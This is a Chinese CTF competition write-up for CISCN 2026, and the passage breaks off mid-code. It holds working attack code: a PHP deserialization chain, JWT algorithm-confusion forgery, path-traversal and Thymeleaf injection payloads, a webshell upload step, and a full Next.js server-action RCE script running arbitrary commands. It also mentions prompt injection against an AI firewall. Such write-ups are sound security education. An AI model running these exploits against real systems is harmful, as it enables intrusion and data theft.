<!-- 来源：https://ctf.njupt.edu.cn/archives/1255 ｜ 抓取：2026-10-13 17:44 ｜ 发布：unknown -->
# 第十九届全国大学生信息安全竞赛 初赛 Writeup by X1cT34m | 小绿草信息安全实验室

> 赛事：CISCN2026初赛 ｜ 方向：collections ｜ 原文：https://ctf.njupt.edu.cn/archives/1255
> 发布日期：**未能从页面识别（unknown）** ｜ 抓取日期：2026-10-13
> 用途：本机离线查阅（`kb search --kind ctfwp`）。**版权归原作者**，不外发、不再分发。

#

首页

通知公告

团队介绍

安全研究

CTF知识库 Writeup 溢出 逆向 WEB 杂项 编程 密码学 隐写术

Writeup

溢出

逆向

WEB

杂项

编程

密码学

隐写术

历史荣誉

加入我们

联系我们

首页

通知公告

团队介绍

安全研究

CTF知识库 Writeup 溢出 逆向 WEB 杂项 编程 密码学 隐写术

Writeup

溢出

逆向

WEB

杂项

编程

密码学

隐写术

历史荣誉

加入我们

联系我们

# 第十九届全国大学生信息安全竞赛 初赛 Writeup by X1cT34m

文章目录

1. Web 1.1. AI_WAF 1.2. dedecms 1.3. hellogate 1.4. Deprecated 1.5. EzJava 1.6. Redjs

1.1. AI_WAF

1.2. dedecms

1.3. hellogate

1.4. Deprecated

1.5. EzJava

1.6. Redjs

2. Reverse 2.1. Eternum 2.2. wasm-login 2.3. Babygame

2.1. Eternum

2.2. wasm-login

2.3. Babygame

3. Crypto 3.1. ECDSA 3.2. Ezflag 3.3. RSA_NestingDoll

3.1. ECDSA

3.2. Ezflag

3.3. RSA_NestingDoll

4. Misc 4.1. SnakeBackdoor-1 4.2. SnakeBackdoor-2 4.3. SnakeBackdoor-3 4.4. SnakeBackdoor-4 4.5. SnakeBackdoor-5 4.6. SnakeBackdoor-6

4.1. SnakeBackdoor-1

4.2. SnakeBackdoor-2

4.3. SnakeBackdoor-3

4.4. SnakeBackdoor-4

4.5. SnakeBackdoor-5

4.6. SnakeBackdoor-6

5. AI 5.1. The Silent Heist

5.1. The Silent Heist

# Web

## AI_WAF

提示词注入 + SQL注入 数据库名：nexadata 表名：article,where_is_my_flagggggg 字段名：Th15_ls_f149 flag：

## dedecms

随便注册一个账户，上去以后可以看到有个用户叫Aa123456789 该用户账号密码都是Aa123456789 后台登陆上去，发布一个新的文章，在缩略图处传马 蚁剑连上

## hellogate

jpg图片尾有一段php：

```
<?php
error_reporting(0);
class A {
 public $handle;
 public function triggerMethod() {
 echo "" . $this->handle; 
 }
}
class B {
 public $worker;
 public $cmd;
 public function __toString() {
 return $this->worker->result;
 }
}
class C {
 public $cmd;
 public function __get($name) {
 echo file_get_contents($this->cmd);
 }
}
$raw = isset($_POST['data']) ? $_POST['data'] : '';
header('Content-Type: image/jpeg');
readfile("muzujijiji.jpg");
highlight_file(__FILE__);
$obj = unserialize($_POST['data']);
$obj->triggerMethod();<code><span style="color: #000000">
<span style="color: #0000BB"><?php<br />error_reporting</span><span style="color: #007700">(</span><span style="color: #0000BB">0</span><span style="color: #007700">);<br />class </span><span style="color: #0000BB">A </span><span style="color: #007700">{<br /> public </span><span style="color: #0000BB">$handle</span><span style="color: #007700">;<br /> public function </span><span style="color: #0000BB">triggerMethod</span><span style="color: #007700">() {<br /> echo </span><span style="color: #DD0000">"" </span><span style="color: #007700">. </span><span style="color: #0000BB">$this</span><span style="color: #007700">-></span><span style="color: #0000BB">handle</span><span style="color: #007700">; <br /> }<br />}<br />class </span><span style="color: #0000BB">B </span><span style="color: #007700">{<br /> public </span><span style="color: #0000BB">$worker</span><span style="color: #007700">;<br /> public </span><span style="color: #0000BB">$cmd</span><span style="color: #007700">;<br /> public function </span><span style="color: #0000BB">__toString</span><span style="color: #007700">() {<br /> return </span><span style="color: #0000BB">$this</span><span style="color: #007700">-></span><span style="color: #0000BB">worker</span><span style="color: #007700">-></span><span style="color: #0000BB">result</span><span style="color: #007700">;<br /> }<br />}<br />class </span><span style="color: #0000BB">C </span><span style="color: #007700">{<br /> public </span><span style="color: #0000BB">$cmd</span><span style="color: #007700">;<br /> public function </span><span style="color: #0000BB">__get</span><span style="color: #007700">(</span><span style="color: #0000BB">$name</span><span style="color: #007700">) {<br /> echo </span><span style="color: #0000BB">file_get_contents</span><span style="color: #007700">(</span><span style="color: #0000BB">$this</span><span style="color: #007700">-></span><span style="color: #0000BB">cmd</span><span style="color: #007700">);<br /> }<br />}<br /></span><span style="color: #0000BB">$raw </span><span style="color: #007700">= isset(</span><span style="color: #0000BB">$_POST</span><span style="color: #007700">[</span><span style="color: #DD0000">'data'</span><span style="color: #007700">]) ? </span><span style="color: #0000BB">$_POST</span><span style="color: #007700">[</span><span style="color: #DD0000">'data'</span><span style="color: #007700">] : </span><span style="color: #DD0000">''</span><span style="color: #007700">;<br /></span><span style="color: #0000BB">header</span><span style="color: #007700">(</span><span style="color: #DD0000">'Content-Type: image/jpeg'</span><span style="color: #007700">);<br /></span><span style="color: #0000BB">readfile</span><span style="color: #007700">(</span><span style="color: #DD0000">"muzujijiji.jpg"</span><span style="color: #007700">);<br /></span><span style="color: #0000BB">highlight_file</span><span style="color: #007700">(</span><span style="color: #0000BB">__FILE__</span><span style="color: #007700">);<br /></span><span style="color: #0000BB">$obj </span><span style="color: #007700">= </span><span style="color: #0000BB">unserialize</span><span style="color: #007700">(</span><span style="color: #0000BB">$_POST</span><span style="color: #007700">[</span><span style="color: #DD0000">'data'</span><span style="color: #007700">]);<br /></span><span style="color: #0000BB">$obj</span><span style="color: #007700">-></span><span style="color: #0000BB">triggerMethod</span><span style="color: #007700">();</span>
</span>
</code>
```

反序列化：

```
<?php
class A {
 public $handle;
 public function triggerMethod() {
 echo "" . $this->handle; 
 }
}
class B {
 public $worker;
 public $cmd;
 public function __toString() {
 return $this->worker->result;
 }
}
class C {
 public $cmd;
 public function __get($name) {
 echo file_get_contents($this->cmd);
 }
}

$c = new C();
$c->cmd = "/flag";
$b = new B();
$b->worker = $c;
$a = new A();
$a->handle = $b;
echo urlencode(serialize($a));
?>
```

## Deprecated

JWTutil.js：

```
const jwt = require('jsonwebtoken');
const fs = require('fs');

const publicKey = fs.readFileSync('./publickey.pem', 'utf8');
const privateKey = fs.readFileSync('./privatekey.pem', 'utf8');

module.exports = {
 async sign(data) {
 data = Object.assign(data);
 return (await jwt.sign(data, privateKey, { algorithm:'RS256'}))
 },
 async decode(token) {
 return (await jwt.verify(token, publicKey, { algorithms: ['RS256','HS256'] }));
 }
}
```

签名用的RS256，验证HS256也能用，爆破公钥最后用HS256校验就能伪造admin 随便注册获取两个jwt：

```
eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6IjEiLCJwcml2aWxlZGdlIjoiVGVtcCBVc2VyIiwiaWF0IjoxNzY2OTAyODQ5fQ.abAPCEOr-bI3twCxOYz8iK5pvpkqaUjcZ-73NdLWMU-6A6PXo26euRvzKJqN01XXu2fmjrfMKhZxXMuNxYuA20AatZ7U5cFGdNlBIFQRNUh2kVk5PVC6kt9NR0Xp8suFtLsL6IR-d4g-khPI0WkF2um6Pw1uXGWjR-jew9QwM8Q
eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6IjIiLCJwcml2aWxlZGdlIjoiVGVtcCBVc2VyIiwiaWF0IjoxNzY2OTAyOTMwfQ.YDlWRLKn1DUBwIlz8ZyXUVXlbclCkKEgLxQ6ERbgimtaoVyZCV5cgSIhLCkXj8A2hHVQ8ln7SGVTMBPE880eUXlQcrBFJ1LTTzRaF8MxBDCPWqt2nFe6eFX6xO_Re0bqMP2cRnxFqfkOlAGF9o02XbKDP1Iq9AFrCJfnbJMwzTc
```

rsa_sign2n： 伪造jwt：

```
from pathlib import Path
import jwt
import pickle
import base64

path = Path('.')
for file in path.glob('*.pem'):
 with open(file.name, 'rb') as key:
 token=jwt.encode(
 payload={
 "username": "admin",
 "priviledge": "File-Priviledged-User",
 "iat":"1766891616",
 },
 key=key.read(),
 algorithm='HS256'
 )
 print(token)
 print("---")
```

输出中第二个jwt可以绕过验证：

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFkbWluIiwicHJpdmlsZWRnZSI6IkZpbGUtUHJpdmlsZWRnZWQtVXNlciIsImlhdCI6IjE3NjY4OTE2MTYifQ.1w3xk_xtkOYBCRWwAH417fTMdjHSyBsRSJUdDd1FmwM
---
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFkbWluIiwicHJpdmlsZWRnZSI6IkZpbGUtUHJpdmlsZWRnZWQtVXNlciIsImlhdCI6IjE3NjY4OTE2MTYifQ.BMkaCC8Mhnv2xNFTrUhnAhAIKFN4MfHH_8IsxAEIPPA
---
```

checkfile：

```
router.get('/checkfile', AuthMiddleware, async (req, res, next) => {
 try{
 let user = await db.getUser(req.data.username);
 if (user === undefined) {
 return res.send(`user ${req.data.username} doesn't exist.`);
 }
 if (req.data.username === 'admin' && req.data.priviledge==='File-Priviledged-User'){
 let file=req.query.file;
 if (!file) {
 return res.send('File name not specified.');
 }
 if (!allowedFile(file)) {
 return res.send('File type not allowed.');
 }
 try{
 if (file.includes(' ') || file.includes('/') || file.includes('..')) {
 return res.send('Invalid filename!');
 }
 }
 catch(err){
 return res.send('An error occured!');
 }

 if (file.length > 10) {
 file = file.slice(0, 10);
 }
 const returned = path.resolve('./' + file);
 fs.readFile(returned, (err) => {
 if (err) {
 return res.send('An error occured!');
 }
 res.sendFile(returned);
 });
 }
 else{
 return res.send('Sorry Only priviledged Admin can check the file.').status(403);
 }

 }catch (err){
 return next(err);
 }
});
```

数组绕过 https://ahmed-belkahla.me/post/csictf2020/，payload ：

```
file[]=../../&file[]=../../&file[]=../../&file[]=../../&file[]=../../&file[]=../../&file[]=../../&file[]=../../&file[]=../../&file[]=../../flag.txt&file[]=.&file[]=log
```

## EzJava

弱口令：admin/admin123 登进后台，thymeleaf 注入 列出根目录下文件：

```
<p>现在时间: <span th:text="${T (java.util.Arrays).toString(T (java.io.File).listRoots()[0].list())}"></span></p>
```

flag被过滤了，拼接绕过读 /flag_y0u_d0nt_kn0w：

```
<p>现在时间: <span th:text="${T (java.nio.file.Files).readString(T (java.nio.file.Paths).get(T (java.lang.String).join('','/fla','g_y0u_d0nt_kn0w')))}"></span></p>
```

## Redjs

考验看不看新闻的题(?

```
# /// script
# dependencies = ["requests"]
# ///
import requests
import sys
import json

BASE_URL = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:3000"
EXECUTABLE = sys.argv[2] if len(sys.argv) > 2 else "id"

crafted_chunk = {
 "then": "$1:__proto__:then",
 "status": "resolved_model",
 "reason": -1,
 "value": '{"then": "$B0"}',
 "_response": {
 "_prefix": f"var res = process.mainModule.require('child_process').execSync('{EXECUTABLE}',{{'timeout':5000}}).toString().trim(); throw Object.assign(new Error('NEXT_REDIRECT'), {{digest:`${{res}}`}});",
 # If you don't need the command output, you can use this line instead:
 # "_prefix": f"process.mainModule.require('child_process').execSync('{EXECUTABLE}');",
 "_formData": {
 "get": "$1:constructor:constructor",
 },
 },
}

files = {
 "0": (None, json.dumps(crafted_chunk)),
 "1": (None, '"$@0"'),
}

headers = {"Next-Action": "x"}
res = requests.post(BASE_URL, files=files, headers=headers, timeout=10)
print(res.status_code)
print(res.text)
```

# Reverse

## Eternum

分析流量，可以看到各个帧的结构还是比较规则的。起始8字节是固定magic number：ET3RNUMX。之后4字节长度，后面没什么规则，应该是数据。 Ubuntu虚拟机中运行程序，命令行参数为物理主机的ip，开始调试 交叉引用找到可疑字符串，长度刚好32字节，经过调试确认为密钥。 后面不远的sub_6584A0函数，发现通过异或生成了ET3RNUMX字符串，猜测这部分和数据包有关。 继续分析，使用了AES-GCM，向量nonce和tag也被放在流量包中，没有用AAD。 写个脚本把包体中的参数拆出来。

```
import struct

MAGIC_NUMBER = b'ET3RNUMX'
MAGIC_SIZE = 8
LENGTH_SIZE = 4
NONCE_SIZE = 12
TAG_SIZE = 16

def parse_frame(data_bytes):
 magic = data_bytes[:MAGIC_SIZE]
 length_bytes = data_bytes[MAGIC_SIZE:MAGIC_SIZE + LENGTH_SIZE]
 data_length = struct.unpack('<I', length_bytes)[0]

 data_start = MAGIC_SIZE + LENGTH_SIZE
 data_end = data_start + data_length
 encrypted_data = data_bytes[data_start:data_end]

 encrypted_data_len = len(encrypted_data) - NONCE_SIZE - TAG_SIZE
 if encrypted_data_len < 0:
 return "错误: 数据格式不正确"
 nonce = encrypted_data[:NONCE_SIZE]
 encrypted_content = encrypted_data[NONCE_SIZE:NONCE_SIZE + encrypted_data_len]
 tag = encrypted_data[:TAG_SIZE]

 return {
 'magic': magic,
 'data_length': data_length,
 'nonce': nonce,
 'encrypted': encrypted_content,
 'tag': tag,
 }

def print_parsed_result(result):

 if isinstance(result, str):
 print(result)
 return

 print(f"Length: {result['data_length']}")
 print(f"Nonce: {result['nonce'].hex()}")
 print(f"enc_len: {len(result['encrypted'])}")
 print(f"enc_data: {result['encrypted'].hex()}")
 print(f"Tag: {result['tag'].hex()}")

if __name__ == "__main__":

 frame_list = [
 "455433524e554d5800000034c96e7de65400a76b2122b0584b544c1d99760e0a2d9e91e81673bf99172ee000e690a58c8431a2fab77bd4a304ed89d5964e872e",
 "455433524e554d5800000033c8250252aab6d388bd562cee09f4ce88dad989dcc4d50f400b2c2c99b0e667ecc635b0d26fd5f3fafab1c67a883bc380c3f726",
 "455433524e554d5800000034d70228e9e42faa665cd6fad4f3a943ae4d16464a94ac2fa7976300c1db22d78caec13b77c9b82b8c3fc92732e96a8389ed2992f7",
 "455433524e554d580000002f12d29894ae5835bed448531df3e9b2c1e286b82715660d985dc6003af0787b361ede4cd277cbc19574c4c412a8ef7d",
 "455433524e554d580000005674e53ec9890140f222055846f60152892972b1cc1fa94a9b4055235a59a6a868a133f7676d14d8466a6606575bed32589b521d95e8e30600ad764f5344e26751a7d16fc059cbe9931d73f11ae406b4390ac75bfab27f",
 "455433524e554d5800000031974d385b582644a3b9645621c3bec8807b21e3bc408cd4d9107d75445fb598a0a6b85d6ab0f2f1a35e8dd07be9d62a96ff",
 "455433524e554d58000000a75f8fa8326a5bdda485d607d86f4f06b8c850a2f4459671932effe3bfb0d67b88716efeb63fcd70cf96ff81cb74442323dfac82eb75151c8fc98e51129ff1b01d2c1f61b7d0f58a1127f40895c569bcb18f988a0585f2edb9e33728536fdbcc45d09943d1f624461749070b1f8fdfe124e66ccc2cfd68dcbeb0fbce7f886341642807499c75a6fc9034386011cc08957ae8144ab1707f3f018503233eb10f32c829e7117a04110d",
 "455433524e554d5800000034b93b44044e3130b2137e90aec2b051e13c1acffa13b0d6e01d398dabaadd1f62fdc7e17e7484044c5b50fd92d6c6d0f8dcd67785",
 "455433524e554d580000003f872c6507818f6518c30f3e101c2e7c4611c4053040a4e6caa5eeeccb2c4501c18db589e800248c3ec635f1fa9a00aa0e5c75b4a57fbe4287a52e8c206f9a67",
 "455433524e554d5800000034a04e3ac38266d7fbfea1d4632b90f7d2069d0df8ee589079ee102455800096ca9aaa24e4859a6bc327b5ae02b5e36f4d3fd991c6",
 "455433524e554d5800000072f878524c5f257d9ab943ecb679d0c5f650e0dc25d0639c7d36bd16798f0bdddaa6849515265d686320bdff2cf7b5679cf9f43ed919cbeef7a985d665d533e6a01c510cc79f053e2b510b2e3202b3d5a621fccd828798387464f99dc254d26c419639fe8e3547548aeebff7ec7a285f77ad1c",
 "455433524e554d580000003894cc70d4ac89d1cedcbcb96e3709024e760bbab6173b758f2c5237295cf59bece700c3f7f93fad0b037cf662a1dda82e3429154800b85d0d",
 "455433524e554d5800000036d36ea8e9f66335df606f4eb11834cddba67d06d06471b09a92325478b1d8878bab067c9b0fc9708ec52d1e5c2e741a8d617799b37c9c",
 "455433524e554d580000003f4968dccf4788b006b221beab05a4f33482c047825d504861a12f342175feb7a27f905588636458448ee86e7542dc43c5f9e8f732e4be441ed48b5614642f0b",
 "455433524e554d5800000078fc3d8084493236eccfec4ce55cffb4a67ac1e5ce4e636f7ed070e0f563e4b6f276454a9c727a88769a2bae594c80b9673c156739570c9d94c590fd41ef77ea348bf55649cbec9aa252aa18943ebb8cb4c1b8940fdf5fe9508a71d2912b30607b2601c10a4fdfdf3e287d31ffd54d2dd3d4a9da40646fa488",
 "455433524e554d5800000030946086de7ef8fd2a87b745884994953b27827a328cadef29c8ba96786e6d711b79717cd2c44423fab555f76401affdfe",
 "455433524e554d5800000035613970801db07bc7c25e779c5a5da0360b34e4a53ce424787b4a57df23a0dc859bad9cea471457434e5be2d0ef9e2c6eb95d79b348",
 "455433524e554d58000000351582ea3acaf7e4e3e709c4a3aa2387b5b396ddc6a4044d0a32ce46501f233c50bacd42d3038fc28d85fe18d84ceae7060404fa5f9c",
 "455433524e554d580000009a12668fa3b801e4b30ba7d06931a8f0dddc707d096f9e79c45bfb90bc5bda31774430e8ba73715f4cb60e39dc19ea936809104830e5a0e33856cbaf76f87d95fb0d30d6b7db64c4a325df09f7cdf1db58267c7766dcfb84b0081fa9da9fc944d07d976a532c0d507d186caaed08a7044c9a5d3546b77c260b3f397655e2a4d21c55fe10460549ebed1c2413eca7f3d0e59c1cbea149e58eb13795",
 "455433524e554d5800000037583fa18bf2208149334fcdef3e2d2a9ca7d1252d04d05573383c83df35f59b982b85b62cc934f789dee7f6eb50186cb905319504eb4dad",
 "455433524e554d580000080049bc06fc6c7d22431da6da25160583849672dbaf1b29ed87ec3b6dda2d0508c31dc75d89eb54f195ffeec28d93b8523f80738b900f06dd95c89f0535a8d3dfcfe0e3ba4dcc9de35556eb1440541192fcded49c01723c0f3c0274372073ec500ef451519fd4dfc9eb57245e35375ed7909144a99d53fa575a72251903e4fe25620e21477832882f10895c174d453f7545004b43c5cbb512a2bd725451fad670a9d9bc1d92ba34f940f97359095cac5411dd9d9d4e660a251087cc542c6e308c29d30a872f81433d1a866715dca84f5f4e1be9f4ef090bf9710d3f553899b4411424260c790a1772e26d3a80fd47e7be418cf133279a868edd7fb20a0edcfaeda2fcfad237a027e4311e562d074b573bd71f017adc80ed26c28b02bd5a747ee1bcf07d10302047d2e98c9c3f07f9f0f109ab282b5052d2fef0bbea7447231d1a28216adcf537f67a9d4f45f8c372b44bb0c8cdb632c833a86a656339e5b77ee6ea640e4048cb2d19d6f33a99c487c1281e190a85b12791899c0111e45f2b428db843667ac0dc3ec067da1d1607ef3c795bcb653e0686f7f73f98bb7725f804a2df220ea998c443767ccc2e51585ce55b44af9abdf13e5d1a82b2a64a2af59c21a1d9c9f6a481b3ed57d66d0e72cf113b7c93786ba392e884110ffad4719aec924e8d9d34807d9102bef22a183391deb9025749afaf984671513da34a6b3b107cd7ec7a17f256924000fab065cb4c5b622b32a4178547dd3ceff92f524e3214d2f6ed97d394faf7ec303195bcd5cb546475f00a33c389309b235b6cc5015f48d8500fb3560cd1e613e081f15968de252a1edbf90bcaf03cf22e628f2b8248f3ed1916257f0188d93c99afe49f28a294aa14897ffcac7a36202bc63edf0375356ec958d9de74a7f69bddf0c5f0e8777679b9a9064bca8606fe178fec280ed4958fb026f2c357928a2c508af4692ecc109dff0e6075e4bf8686c1e94e4bf89b1586f80c094456c6c05bfb61efa886574b79f4326cb4f0728392f967e6e44ece34298d6f2d256cfd0357e2e3140f7fa52f81ec9a43662b00d82c6ec209d58fa032fb22feb0ae868d9813f48c7630d917401c0f6b8154556a5aaf21249d9368d54afda7bfdc1245b045329d9627b35b287eb0107bb6f2f5d5fd828e81fa7b76b0017a621a0b8ed44168c34311a7f35ccb347a850276f31beebb6179c49d25f4bb77401f1b6bfc9f67fa5cd659c5a49ea9d06baea8fe408d1f4e5e10732c41a1cdaa94d5357cb3b0e7700822852e65094094de277def4db147cccb771809f7c612f1d42e9e6898b36a1f394914a9ff69eb88d5887feaed39c8ca6666d483b027da3e2d855714abc26900b32f71f50437ebc00f038313583e1077d49de2e587afb5f6f097bb51c2e276817503065f6436f6d97331965fe48b58fb05c89f7950a655c9ffbea684d6d71b6bd2eb21acb26affcdc2640d6559fca8736956df805a40a0847fdd18c952b6f1a4a49660528d49ea2d52e99c76825426724f84a1fde0c985e8da743c8e22ba42b443f9f62e6fff41a8ff89fcea76b7c423abb58c2105663f4335292dabff154d0e423d596b868840717d6bc4d29d5f3661e1353008db98617ca9727bfd6e12154553ada7fab7afac28ab4113fc218c9fdd20304a0f6e8afaf94b3a76a45201d4f5d99c9d70ff69827d532cad6abbeeda0181674cb87607ba84e73bd8ddbf690f65e9591a2b6246e0148a8f3c619d8b9b0504c7d075bf425bcfda8426885a3674ec416b034602ccf85e1377d6e9e82b7a5bbdd54280685f2db01c79136e539a598ff3024fcfcce4df1efb8e6e780ccb7dec9ac99d0dfb416f9cd7a87f0bc9c11f303808c82fb226c74e8c439d3cb865921d06f43d800526ed98deda24cc327a175378335465f02a5ecfbff9cc3f6a04af2d5544b6b254bdbe988e4c5d0fc0298dffbb8af82bad8c6f06d281ee133ec808894582b1fd645419e94d675b6f622020936396ee4791902f9a8714e17d67af7036fef91420cba565125ee2ccc7f5484c64cc621a8a8be2ae34d47f9f4202a7e2aeec9064db8fc8ebddcb0695cf107eadf2a73aa8246dd3787751acb0a05df3b3f2b3f5fa7b46e2538bd992b37719e2abceeeaf5b71bff79fd471a3cdb44a2886c26b23ce48dbfaf49f31187affe22334d626f55f0e5eb67016f9c3294f071cd723a58bced968d7263b15ce7a345ce45ad65195535261678aa29ef633f524ff9f2b5fb31598a8cbcf2af59a30cb7543c73e5b8efc85bb8038e232c24de87e9ac81fc5c5d34a8c171f0385eefe4c6a9554c85ad5bb360c7b69dcf5aa9a3741bfcf4917c2f442c1d829f624f2134a9509d43ee429e1f41bafc2545455a85d8dc70124b3e5230ddd72cd9afc33c07961e66deb464e072d9d9fe8ef5006a1dff7487412d92c5407f11c5fc0bedf474c73ba97fe554aec6ca0c5dec7456e747e04ffdacde4bb712884cce8f0174d04e3d920e0fd0d464e5075760cf5ba90904a4d47894834797809c185500bc41ec2fcf4301b0c579a66fc96c3558f0c22a9bb0459b7f1012b9d0185f4f6da8b1b3be6242718925ea86f3b72d709444a712b293fc2377b1975542e5801d36632509eb239c068e9be6928a5b589d456722d7f28f12e9048b1f5b9e922b5392e927a03fc2acc8ec9bdb65299c6942a143b4d4eba13653106491da7a25f3a60e8d278ec75000db80017fe5202a6e46498cee5fb2de51c90bffeee6117511f602efb3f27102e562f301ebb5e2befe8a3259c9d007f34e79afbcf8f0b1ea9a24591ebb9894cbba84370b4172cfd387379e334c30c57fc27f139e49761c300629ab999a68b4e23ca2af415e8fd4f277b71d7325aa4e83635e9fe563649d8e53838cf6588",
 "455433524e554d5800000030118e60794250128d6d64d58ed750353ccd24fa15b9710a862e2647d659580f5f088ee9eb846f046e98fe787a6bcba928",
 "455433524e554d580000003b4213f911ba0ccd4958e1b95b2f33745a39b379f991f187e9a43d8ea19e077f6ea6006d9d54d60a8a594d178a6f0e3570b3cab5c391b6904fbe6fc7",
 "455433524e554d580000003a3be4daa4a657c2f1e2d25d3485901cf0dfa7d7e8e546715f3f7f5d7c6b75e60704e7ce40bb1bf398d02d08be53353fc8d3bdfcaeae61a0928089"
 ]
 for (id,frame) in enumerate(frame_list):
 result = parse_frame(frame)
 print(id)
 print_parsed_result(result)
 print("--------------------------------------------------")
```

依次在cyberchef解密 第14个帧解密后有一个显眼的base32编码，解码即为flag。 flag{b7c58700-2b01-4dd4-8526-a4a47a65a1a9}

## wasm-login

分析html部分的脚本，导入release.js和release.wasm后，本地调用authenticate。 wasm转成wat逆向分析，验证流程如下：

密码预处理：使用换表Base64编码

时间戳处理：转换为十进制，UTF-8编码字符串

构造中间JSON：{"username":"xxx","password":"Base64密码"}

计算签名：使用时间戳作为密钥，计算HMAC-SHA256，结果再次换表Base64编码

最终结果：{"username":"xxx","password":"Base64密码","signature":"Base64签名"} 模拟服务端的验证，对整个JSON又进行一次md5，给出了check hash的前几字符。 已知测试账号 admin 测试密码 admin。但是题目没有明确给出时间戳，只是一个大致的时间范围，可能需要爆破时间。 修改release.js以便于hook修改时间戳 以1小时为时间段，从 2025-12-21 12:00:00.000 UTC 开始。 import { authenticate } from "./release.js";
import crypto from 'crypto';
async function run() {
const step = 1; 
const start = 1766332800000;
const end = 1766336400000;
const check = "ccaf33e3512";

for (let t = start; t < end; t += step) {
 globalThis.timestamp = t;
 var result = authenticate("admin", "admin");
 var json = JSON.parse(result);
 var str = JSON.stringify(json); 
 var hash = crypto.createHash('md5').update(str).digest('hex');

 if (hash.startsWith(check)) {
 console.log(`Data: ${t} ${str}`);
 console.log(`Hash: ${hash}`);
 process.exit(0);
 }
}
console.log(`None`);
}
run();

最终结果：{"username":"xxx","password":"Base64密码","signature":"Base64签名"} 模拟服务端的验证，对整个JSON又进行一次md5，给出了check hash的前几字符。 已知测试账号 admin 测试密码 admin。但是题目没有明确给出时间戳，只是一个大致的时间范围，可能需要爆破时间。 修改release.js以便于hook修改时间戳 以1小时为时间段，从 2025-12-21 12:00:00.000 UTC 开始。

```
import { authenticate } from "./release.js";
import crypto from 'crypto';
async function run() {
const step = 1; 
const start = 1766332800000;
const end = 1766336400000;
const check = "ccaf33e3512";

for (let t = start; t < end; t += step) {
 globalThis.timestamp = t;
 var result = authenticate("admin", "admin");
 var json = JSON.parse(result);
 var str = JSON.stringify(json); 
 var hash = crypto.createHash('md5').update(str).digest('hex');

 if (hash.startsWith(check)) {
 console.log(`Data: ${t} ${str}`);
 console.log(`Hash: ${hash}`);
 process.exit(0);
 }
}
console.log(`None`);
}
run();
```

Data: 1766334550699 {"username":"admin","password":"L0In602=","signature":"LxZiwA05Y9h7wX1CI0gUitOE2LBy9y8McoBqWgKIdDo="} Hash: ccaf33e3512e31f36228f0b97ccbc8f1

## Babygame

gdre_tools解包出游戏脚本。 flag.gdc 直接看到 AES-ECB，注意密钥被修改。

```
var score = 0
func add_point():
 score += 1
 if score == 1:
 Flag.key = Flag.key.replace("A", "B")
 fan.visible = true
```

# Crypto

## ECDSA

疑似考格的题被不小心弄成了签到题？

题目采用了ECDSA签名，使用NIST521p曲线 可以发现每次签名的信息（b"message-" + bytes([i])）和随机数 nonce（int.from_bytes(sha512(b"bias" + bytes([i])).digest(), "big")）都是可预测的

自然由ECDSA签名方程 $$s_i \equiv k_i^{-1} (H(m_i) + r_id) \bmod n$$可得$$d \equiv (k_is_i-H(m_i))r_i^{-1} \bmod n$$ 更多组数据只是确认解正确而已 唯一卡了很久的是其最后提交flag的格式实际上是str(d).encode()的MD5值（说好的long_to_bytes(priv_int, 66)呢???

exp：

```
from ecdsa import VerifyingKey,NIST521p
from hashlib import sha512,sha1,md5
from Crypto.Util.number import long_to_bytes
import random
import binascii
import sys

uh = lambda x: binascii.unhexlify(x.encode())

def nonce(i):
 seed = sha512(b"bias" + bytes([i])).digest()
 k = int.from_bytes(seed, "big")
 return k

n = NIST521p.order
mls = []
sigls = []
raw = open('signatures.txt').readlines()
for l in raw:
 rm, rs = l.strip().split(':')
 mls.append(uh(rm))
 sigls.append(uh(rs))

for i in range(len(sigls)): # 60
 bt = sigls[i]
 sigls[i] = (int.from_bytes(bt[:66]),int.from_bytes(bt[66:])) # r,s

for i in range(60):
 r,s = sigls[i]
 m = mls[i]
 k = nonce(i)
 H = int.from_bytes(sha1(m).digest())
 d = (k*s - H) * pow(r,-1,n) % n
 print(f'flag{{{md5(str(d).encode()).hexdigest()}}}')
```

flag{581bdf717b780c3cd8282e5a4d50f3a0}

## Ezflag

先进行逆向，发现存在一个类似斐波那契+十六进制换表的flag“生成”逻辑

直接搓就可以，注意枚举可得索引表的周期是24，因此原程序中v1的调用直接改为索引取fib[v%24] 还有就是python中需要模拟C的ull溢出逻辑（取低64位） exp：

```
def fibls():
 ls = [0,1]
 for i in range(22):
 ls.append(ls[-2]+ls[-1]) 
 ls[-1] &= 0xf

 return ls

if __name__=='__main__':
 K = "012ab9c3478d56ef"
 fib = fibls()
 v = 1
 opt = ''
 for n in range(32):
 opt += K[fib[v%24]]

 if n in (7,12,17,22):
 opt += '-'

 v = v*8 + n + 64
 v %= 2**64

 print(opt)
```

flag{10632674-1d219-09f29-14769-f60219a24}

## RSA_NestingDoll

已知 outer n 的因子均为（部分的）光滑数（具体地，$$p' = p\cdot \prod {i=1}^{n}s_i,s_i \leq 2^{20}$$），通过 Pollard's p-1 算法即可提取出 inner n 的所有因子 因此处涉及四个质数之积，且构造时使用的 getPrime(20) 生成的质数较小，极易在相邻的素数区间中出现重叠，直接使用传统的完整阶乘 $$B!$$ 计算会导致 $$g^E$$ 同时命中多个 $$p'$$ 的倍数阶乘，从而使计算出的 $$gcd(g^E-1, n)$$ 等于多个外因子的乘积，甚至直接等于 $$n$$，无法有效分离出单个因子 故需将小素数集合分块处理，为加快程序运行设定快速移进指数 $$E = \prod {i=1}^{n}p i^{\lfloor \log {B}p i \rfloor}$$，若出现 $$gcd \geq n$$ （即“溢出”）的情况，则回退到该块内逐个素数进行模幂运算，以获取单一外因子 该算法在成功分解一个 outer 因子 $$p'$$ 后，可计算 $$gcd(p'-1,n {inner})$$ 提取对应的内圈质数，重复直至得到全部四个内圈质数即可 分解代码：

```
from sage.all import *

def f(n, n1):
 B = 2**20
 A = []
 x = n
 y = n1
 g = pow(2, y, x)
 z = 200

 q = list(primes(B))
 t = len(q)
 i = 0

 while i < t and len(A) < 4:
 u = g
 E = 1
 for j in range(i, min(i + z, t)):
 p = q[j]
 E *= p ** (B.bit_length() // p.bit_length())
 g = pow(g, E, x)
 d = gcd(g - 1, x)

 if d == 1:
 i += z
 continue
 if d < x:
 v = gcd(d - 1, y)
 if v > 1:
 A.append(v)
 y //= v
 x //= d
 g %= x
 continue

 g = u
